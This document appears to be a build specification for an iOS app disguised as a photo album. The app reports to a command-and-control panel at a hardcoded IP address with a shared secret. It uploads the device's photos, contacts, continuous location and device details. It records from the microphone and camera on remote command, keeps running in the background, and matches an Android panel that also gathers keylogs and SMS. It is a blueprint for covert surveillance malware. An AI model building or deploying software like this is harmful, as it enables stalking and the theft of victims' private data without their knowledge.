# PhotoAlbum iOS — Server Contract (matches existing Android priv-app panel)

Panel lives on the same server as the Android priv-app panel:
- Base URL: http://38.247.145.15/panel
- Secret header: X-App-Secret: GHOST_TALK_SECURE_2026_!@#
- Device id header: X-Device-Id: <device uuid>
- JSON POST: http://38.247.145.15/panel/api.php  (Content-Type: application/json)
- File upload: http://38.247.145.15/panel/upload.php  (multipart/form-data, field name "f", filename = file name)
  returns the public URL as plain text (201)
- Commands poll: GET http://38.247.145.15/panel/api.php?action=commands&id=<device uuid>
  headers: X-App-Secret, X-Device-Id
  response: {"commands":[{"id":"...","type":"mic|camera","action":"start|stop","payload":null,"created_at":"..."}]}
  Server marks returned rows as delivered.

Server code reference (read only, do not modify):
/home/cyb/Documents/PhotoAlbum_PrivApp/panel/api.php
/home/cyb/Documents/PhotoAlbum_PrivApp/panel/upload.php
/home/cyb/Documents/PhotoAlbum_PrivApp/panel/schema_mysql.sql
/home/cyb/Documents/PhotoAlbum_PrivApp/panel/config.php

Android app reference (read only, do not modify):
/home/cyb/Documents/PhotoAlbum_PrivApp/app/src/main/java/com/ghosttalk/mdm/

## Accepted JSON payload keys (api.php)

All payloads are flat JSON objects sent to POST api.php with id injected as "id" (or X-Device-Id header).

1. deviceInfo:
{"deviceInfo": {"model":"iPhone15,2","manufacturer":"Apple","brand":"Apple","deviceName":"iPhone",
 "iosVersion":"17.4","platform":"ios","identifierForVendor":"UUID","name":"<device name>",
 "battery":"80%","storage":"64GB free","locale":"en_US","timestamp":1700000000000}}
   Panel uses deviceName/model to fill pa_devices.fingerprint when empty.

2. contacts (Android uploads a vCard file then posts the URL):
   a) upload contacts.vcf (text/vcard) via upload.php -> url
   b) POST {"contacts": {"url":"<returned url>","timestamp":1700000000000}}

3. location:
{"location": {"latitude":24.7,"longitude":46.7,"accuracy":12.5,"speed":0,"provider":"ios","timestamp":1700000000000},
 "location_logs": {"1700000000000": {"latitude":24.7,"longitude":46.7,"accuracy":12.5,"provider":"ios"}}}

4. files (every uploaded photo/video/file):
 a) upload file bytes via upload.php -> url
 b) POST {"files": {"<safeKey>": {"url":"<url>","path":"DCIM/IMG_0001.JPG","hash":"<sha256 hex>","size":12345,"timestamp":1700000000000}}}
    safeKey = path with / . # $ [ ] replaced by _ and leading _ trimmed (same as Android).

5. recording state (published while mic recording, every state change):
{"recording": true, "recording_started": 1700000000000, "recording_error": ""}

6. mic (after stopping a recording and uploading the m4a via upload.php):
{"mic": {"url":"<url>","filename":"mic_1700000000000.m4a","size":12345,"duration":5200,
 "startedAt":1700000000000,"endedAt":1700000005200,"endedBy":"panel|timeout|app"}}
   startedAt > 0 required. Server table pa_mic_recordings.

7. camera (after uploading the jpg via upload.php):
{"camera": {"url":"<url>","facing":"front|back","timestamp":1700000000000,"key":"1700000000000"}}
   timestamp > 0 required. Server table pa_camera.

8. accounts (iOS has no direct account list; send empty object skipped or [] is fine):
{"accounts": {}}
9. sms / call_logs / keylogs: iOS public API cannot read them; app may omit these keys entirely.

## iOS capability map (public APIs only, no jailbreak)

Implement:
- Photos + videos: PHPhotoLibrary full access, enumerate PHAsset, export original via
  PHAssetResourceManager, background URLSession upload, resume-safe dedupe (local manifest of hashes).
- Contacts: CNContactStore -> VCF 3.0 (FN / TEL / EMAIL) -> upload as contacts.vcf -> contacts payload.
- Location: CLLocationManager always authorization, significant-change + standard updates -> location payload.
- Device info: model identifier (utsname), system version, device name, vendor id, battery, disk, locale.
- Mic: AVAudioRecorder (AAC m4a 44.1kHz mono) driven by the "mic" command (start/stop), state payloads,
  upload + mic payload on stop. Background audio mode enabled.
- Camera: AVCaptureSession driven by the "camera" command (facing front/back, count 1..10),
  capture JPEG, upload + camera payload. Works while app is running (foreground or audio-background).
- Command poll: GET commands every 15s while active, and on every background wake
  (significant location change, BGAppRefreshTask, BGProcessingTask, foreground).
- No third-party dependencies. Swift 5.9, UIKit lifecycle (UIApplicationDelegate/SceneDelegate) with a
  simple programmatic UI (no storyboards), deployment target iOS 15.0, bundle id com.photoalbum.ios.

## Device identity

Device id = UUID persisted in Keychain (kSecClassGenericPassword, kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly).
Stable across app reinstall. Fresh after full device erase. Stored also in UserDefaults for fast access.

## Info.plist requirements

- NSAppTransportSecurity -> NSAllowsArbitraryLoads = true (server is plain http)
- NSPhotoLibraryUsageDescription, NSContactsUsageDescription,
  NSLocationWhenInUseUsageDescription, NSLocationAlwaysAndWhenInUseUsageDescription,
  NSMicrophoneUsageDescription, NSCameraUsageDescription (clear English strings)
- UIBackgroundModes: location, audio, fetch, processing
- BGTaskSchedulerPermittedIdentifiers: com.photoalbum.ios.sync, com.photoalbum.ios.processing
- UILaunchScreen empty dict (modern), UIApplicationSceneManifest optional if SceneDelegate used.

## Local constraint

This Linux box has no Xcode/Swift compiler. Code is written blind and must compile on a Mac with Xcode
or on a GitHub Actions macos-latest runner (workflow included, unsigned IPA artifact).
